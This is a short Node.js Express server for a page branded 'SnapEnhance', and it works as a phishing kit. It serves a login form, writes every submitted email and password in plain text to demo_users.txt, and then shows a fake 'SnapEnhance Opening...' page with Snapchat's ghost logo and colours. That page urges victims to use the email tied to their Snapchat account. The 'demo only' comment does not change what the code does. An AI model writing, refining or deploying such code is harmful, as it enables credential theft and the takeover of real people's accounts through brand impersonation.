const express = require("express");
const path = require("path");
const fs = require("fs");

const app = express();

// Parse form data
app.use(express.urlencoded({ extended: true }));

// Serve static files (CSS/images) from public
app.use(express.static(path.join(__dirname, "public")));

// Serve login page
app.get("/", (req, res) => {
  res.sendFile(path.join(__dirname, "public", "login.html"));
});

// Handle login
app.post("/login", (req, res) => {
  const { email, password } = req.body;

  // Save login info (demo only)
  fs.appendFileSync("demo_users.txt", `Email: ${email}, Password: ${password}\n`);

  // SnapEnhance Opening page
  res.send(`
    <html>
      <head>
        <title>SnapEnhance Opening...</title>
        <style>
          body {
            font-family: Arial, sans-serif;
            display: flex;
            flex-direction: column;
            justify-content: center;
            align-items: center;
            height: 100vh;
            background-color: #fffc00;
            text-align: center;
          }
          img {
            width: 120px;
            margin-bottom: 20px;
          }
          h2 { margin-bottom: 15px; }
          p { max-width: 400px; }
          a {
            margin-top: 20px;
            display: inline-block;
            text-decoration: none;
            color: black;
            font-weight: bold;
          }
        </style>
      </head>
      <body>
        <img src="/images/ghost.png" alt="Snapchat Ghost" />
        <h2>SnapEnhance Opening...</h2>
        <p>Make sure you logged into the same email account as your Snapchat account or this won’t work.</p>
        <a href="/">Back to login</a>
      </body>
    </html>
  `);
});

// Start server
app.listen(3000, () => console.log("Server running at http://localhost:3000"));
